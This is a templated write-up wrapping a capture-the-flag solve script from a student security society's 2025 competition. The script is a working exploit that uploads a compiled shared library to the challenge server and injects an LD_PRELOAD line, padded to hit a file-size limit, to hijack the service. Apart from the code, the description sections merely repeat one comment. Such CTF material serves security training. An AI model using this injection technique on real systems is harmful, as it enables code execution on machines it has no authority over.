# sol

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5478710A3B307490`
> Repository: unswsecsoc/2025-k17-ctf
> Original path: misc/ladiesfirst/sol/solve.py
> Source: https://github.com/unswsecsoc/2025-k17-ctf/blob/87a8b7fa3a11676233f64ab30f1a040f182fcebc/misc/ladiesfirst/sol/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2025 K 17 CTF
**Difficulty:** 

## Description

# Don't forget to max out the file size limit!!!!!!!!

## Concept

# Don't forget to max out the file size limit!!!!!!!!

## Objective

Use the documented sol script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- sol
- miscellaneous

## Tools

pwntools, file

## Phases

### analysis: Review the documented script

# Don't forget to max out the file size limit!!!!!!!!

**Expected:** The script's inputs and assumptions match the target.

### exploitation: sol

Run the documented sol script with challenge-specific values.

```python
from pwn import *
import os

p = remote("challenge.secso.cc", 7006)

os.system("make")
with open("libpreload.so", "rb") as f:
    p.send(f.read())

## Don't forget to max out the file size limit!!!!!!!!
p.send(b'\nLD_PRELOAD = /tmp/config' + b'\nv1 = ' + (b'1' * 5000) + b'\n')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `unswsecsoc/2025-k17-ctf`
- Path: `misc/ladiesfirst/sol/solve.py`
- Commit: `87a8b7fa3a11676233f64ab30f1a040f182fcebc`
- URL: https://github.com/unswsecsoc/2025-k17-ctf/blob/87a8b7fa3a11676233f64ab30f1a040f182fcebc/misc/ladiesfirst/sol/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
